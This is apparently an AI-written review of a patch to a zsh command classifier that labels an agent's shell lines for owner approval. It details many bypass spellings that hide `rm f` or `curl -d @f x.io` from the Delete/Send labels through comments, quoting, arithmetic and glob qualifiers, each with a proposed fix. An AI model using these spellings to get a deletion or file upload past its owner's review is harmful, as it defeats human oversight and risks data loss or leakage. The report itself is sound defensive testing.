Verdict: LAND AFTER FIXES

Head reviewed: ee89a99a (`fix/task-630-shell-low`) on main 3324b343.

# Review round 1: task 630, the LOW findings from review-531-r2

## Method

- Clean clones: `/w/rv-630` (head) and `/w/rv-630-base` (main 3324b343).
- Read the full diff: `classify.py`, `quoting.py`, `substitution.py`, `flags.py`, `runner.py`, `sandbox.py` and `hands.md`.
- Ran four sub-agents in parallel:
  - comment and arithmetic attacker;
  - runtime-evaluation attacker;
  - punctuation and `mdls` attacker;
  - reader: runner, sandbox, docs, an over-labelling sweep and the checks.
- I re-ran every finding below on both trees myself. I also ran the disputed lines under `zsh -f -c` 5.9 in a fresh `mktemp -d` directory, using `touch HIT` as a stand-in for `rm f` / `curl`.
- Probe scripts are in `/w/rv630-probes/`. Nothing was committed or pushed.

## Checks (from `engine/` on head)

- `uv run pytest -q tests/unit -k shell`: **484 passed**, 3340 deselected.
- `uv run ruff check .` and `uv run ruff format --check .`: clean.
- `uv run basedpyright`: **6 errors**, all in `tests/unit/test_shell_label_variants.py`:
  - :15 imports the private `_segments` (reportPrivateUsage);
  - :74 `_segments(source)[-1]` on an Optional;
  - :117 the untyped `lambda word, _args: …` (4 errors).

  CI runs basedpyright, so the PR fails CI as it stands.
- **Do the tests fail on main?** I copied the new test file onto main: 30 failed, 5 passed. The 5 that pass are the controls: the plain-comment-vs-real-shell cases and `mdls -name`. Every claimed fix has a regression test that fails on main.

## Status of each claimed fix

| r2 item | Status |
|---|---|
| Arithmetic `#` (`print $(( #x )) ; rm f`) | Fixed for that line. The class is still open, with one new regression (finding 3). |
| Comment apostrophe hiding `"$(rm f)"` / `` "`rm f`" `` | Fixed for that line. A double-quote variant regressed (finding 2). |
| `(e)` / `(%%)` / `${(s:):e)…}` | Fixed for the tested spellings. `${(j)x)e)v}` is still missed (finding 4). Over-labels common flags (finding 5). |
| Glob qualifier `*(e:…:)` / `*(+fn)` | Fixed only when `e`/`+` is the first qualifier letter (finding 4). Over-labels array assignments (finding 5). |
| `ls;(rm f)`, `ls\|(rm f)`, `&&(`, `\|\|(`, `&(`, `\|&(`, `() { rm f }` | Fixed; all give `delete`. A quoted-punctuation argument regressed (finding 1). |
| `mdls --plist out`, `--pl out`, `--plist=out` | Fixed. `--p`, `--pli`, `-plist=out`, `-rp` and `-r -plist` also ask. `mdls -name kMDItemFSName f` and `-raw` stay safe. |
| `~/Library/Preferences/.wrangler` | Sealed as `subpath` in both the tainted and untainted profiles (`sandbox.py:171`). |
| `find_anchor` raising in a synchronous run | Fixed (`runner.py:289-305`). The kill runs in the `finally` when the run did not complete, and `_stop_tasks` still runs after a second cancel. The test exercises the real `run()`. |

**No line was found that head classifies `safe` while zsh writes, deletes or sends.** `_is_safe` (`classify.py:243`) rejects any raw line that contains a metacharacter. Every bypass below needs one of `$ ( ) ; | & < > \`` or a newline, so all of them still ask the owner. They lose the specific Delete/Send label. That matters for an owner with a Delete or Send Block policy, and for the warning shown on the approval card.

## Findings

### MEDIUM

**1. The new comment stripping makes the substitution scanner lose labels that main kept (new regression).**

`substitution.py:148` now scans `without_comments(line)` instead of the raw line. The stripper misjudges three cases, and each one now deletes a `$(…)` that zsh runs. Head gives `run_commands` for every line below; main gave `delete` or `send`; zsh ran the hidden command each time.

- **`"` inside a comment in a `$(…)` body.** `in_double` toggles on every `"`, with no nesting (`quoting.py:101`):
  - `echo "$(ls #"⏎) #x $(rm f)"`: main `delete, run_commands`.
  - Same with backticks: ``echo "`ls #"⏎` #x $(rm f)"``.
- **Arithmetic counter fooled by parens inside `${…}`** (`quoting.py:102-106`):
  - `echo $(( ${x#[(]} 1 )) # it's⏎rm f 'x'`: main `delete, run_commands`.
  - The counter stays above 0, so the real comment is kept and its apostrophe swallows line 2.
- **`#` after a glob `(` inside a word is read as a comment.** `(`, `|` and `` ` `` are in `_WORD_BREAK` (`quoting.py:69`):
  - `ls (#i)x $(rm f)`: main `delete`.
  - `ls *(#q.) "$(curl -d @f x.io)"`: main `send`.

Main already dropped the segments after `(#` (`ls i(|#) ; rm f`, `` echo `#` ; rm f ``). What is new is that the substitution is dropped too.

**Smallest robust fix:** union the raw and stripped views, so that stripping can only add labels:
- scan expansions on both `line` and `without_comments(line)`, and union the bodies;
- take segments from both the stripped `for_shlex` and a `for_shlex` that skips `without_comments`;
- keep `safe` only when both views agree.

That also gives belt-and-braces cover for r2 finding 1. Patching the stripper's own quote and paren tracking would stay fragile.

Regression rows: the five lines above.

**2. A quoted argument made only of `;|&()` now splits the command (new regression).**

At `classify.py:208`, `_GROUP_PUNCTUATION.issuperset(word)` is applied after shlex has removed the quotes:

| line | head | main | effect |
|---|---|---|---|
| `find . -name '()' -delete` | `run_commands` | `delete` | zsh deletes the file `()` |
| `find . -name '))' -delete`, `find . -name ';(' -delete` | `run_commands` | `delete` | same |
| `rsync -e '()' a host:b` | `run_commands` | `send` | network copy |

**Fix:** split only on tokens that shlex produced in punctuation state, using a small shlex subclass. Or classify with and without the new rule and union the kinds.

### LOW

**3. The arithmetic `#` class is not closed** (same on head and main, `quoting.py:102-106`). Each line deleted `f` under zsh and gets only `run_commands`:
- `echo $(( ${x#))} + #x )) ; rm f`
- `echo $(( ${x:+))} #x )) ; rm f`
- `echo $(( ${x#[)][)]} + #x )) ; rm f`

The fix in finding 1 covers these.

**4. Runtime-evaluation spellings that still get only `run_commands`** (same on head and main). Each was confirmed under zsh.

- **A qualifier whose first letter is not `e`/`+`** (`substitution.py:132-138`). The check requires `(e`/`(+` right at the `(`, and `)` is in its break set:
  - `print *(.e:'rm f':)` (verified: it ran);
  - `*(Ne:…:)`, `*(oe:…:)`, `*(^e:…:)`;
  - `*(N+fn)`, `f(.+fn)`;
  - `f(\e:'rm f':)`;
  - `setopt extendedglob; print f(#qe:'rm f':)`;
  - `print (f)(e:'rm f':)`.

  **Fix:** for an unquoted `(` that is not at a word start, remove backslashes, skip an optional `#q`, and mark the line opaque if the text up to the matching `)` contains `e` or `+`.
- **`)` used as the flag delimiter** (`substitution.py:85-96`). `_eval_flag` ends the flag group at the first `)`:
  - `v='$(rm f)'; print ${(j)x)e)v}` (verified: it ran);
  - `${(s)x)e)…}`.

  **Fix:** walk the flags and skip each delimited argument of `j s l r g I Z _ p`.
- **A quote inside arithmetic derails the scanner:**
  - `print $(( ##' )) f(e:rm\ f:)`;
  - `print $(( ##' )) $(rm f)`, which loses `delete` on main too.
- **A here-doc body holding `'` hides a later qualifier:** `cat <<E⏎'⏎E⏎print f(e:rm\ f:)`.
- **Out of scope; never claimed by the patch.** A variable's value is re-evaluated in arithmetic or a subscript:
  - `y=(1); x='y[$(rm f)]'; print $((x))`;
  - `(( x ))`, `${y[x]}`, `[[ x -eq 1 ]]`, `${(P)x}`;
  - `setopt promptsubst; print -P '$(rm f)'`.

  hands.md's new sentence promises Delete+Send review for "opaque zsh parameter flags and executable glob qualifiers". The gaps above fall inside that sentence. The arithmetic re-evaluation does not, so either narrow the wording or note it.

**5. Over-labelling: common harmless lines now carry Delete and Send warnings.**

None of these lines was safe on main, and none became safe on head. Each was `run_commands` and is now `delete, run_commands, send`, so the owner sees a delete+send warning for harmless zsh.

| line | cause |
|---|---|
| `arr=(eggs ham); echo $arr` | `=(e` counts as a qualifier (`substitution.py:136`). **Array assignment is the most common case**; also `files=(examples/*.py)` and `nums=(+1 -1)` |
| `ls *.(eps\|pdf)` | `.(e` counts as a qualifier |
| `cat some(e).log`, `echo foo(+)` | parenthesised file names |
| `echo ${arr[(e)foo]}`, `echo $arr[(e)x]` | subscript exact-match flag, not evaluation |
| `echo "${(@)arr}"`, `print -l "${(@)argv}"` | `@` is not alphabetic (`substitution.py:96`) |
| `echo ${(j:,:)arr}`, `echo ${(s:/:)PWD}`, `echo ${(l:10::0:)x}`, `echo ${(@k)assoc}` | delimiter flags are treated as opaque |
| `echo ${(%):-%n}` | `%` is opaque by design. Defensible, but without `promptsubst` it runs no code |

**Fixes:**
- Exclude `=` and `[` contexts from `_is_code_qualifier`. An array assignment `name=(…)` and a subscript `[(…)` are not glob qualifiers.
- Parse the flag letters: skip each delimited argument, and treat `@ k v U L …` as inert. Only `e`, `%` (or only `%%`) and an unparsable group should be opaque.
- Only the last parenthesised group of a word with no unquoted `|` can be a qualifier.

**6. `hands.md:81-82`: the wrangler sentence breaks the bullet.**
- It is inserted between "sealed paths resolve symlinks before the check." and "`docker` and `kubectl` therefore cannot read …", so the "therefore" now follows wrangler.
- "alongside its other locations" points at nothing: `.wrangler`, `.config/.wrangler`, opencode, configstore, rclone and `.s3cfg` are not listed (already missing on main).
- There is a stray hard line break after "directory".
- The comment-stripping and punctuation-run changes are not documented.

**7. basedpyright fails on the new test file** (6 errors, listed under Checks). Fixes:
- give `_segments` a public test seam, or add a targeted ignore;
- `assert segments is not None` before indexing;
- type the lambda through a `def`.

### Nits

- `mdls -W plist out /` stays `safe`. It writes only if macOS `mdls` registers glibc's `W;` extension, which is very unlikely. Adding `W` to the `mdls` short flags (`flags.py:41`) costs nothing. Not verified on a Mac.
- If `_finish` raises a non-cancel exception after a kill, the cleanup runs `_kill_and_wait` a second time. That is harmless: the sweep repeats and `kill_tree` is skipped once reaped.
- The runner regression test lives in `test_shell_label_variants.py`. A runner-named file would be easier to find.
- Seen while probing, older than this patch: `PATH=.; rm f` is labelled only `delete`, so a Delete Allow policy would run a planted `./rm`. Worth its own task.

## Not verified

- Behaviour that only shows on a Mac: real `mdls` long-option parsing (the brief states macOS 26 writes), and Seatbelt matching of the new `subpath`.
- The full engine suite. Only the shell subset was run, as requested.

## Required before landing

- Finding 7: CI is red.
- Findings 1 and 2: the patch makes labels worse than main for lines main handled.
- Finding 5's array-assignment, subscript and `(@)`/`(j…)` cases: a daily annoyance.

Findings 3, 4 and 6 are cheap and can go in the same pass or follow.

LAND AFTER FIXES
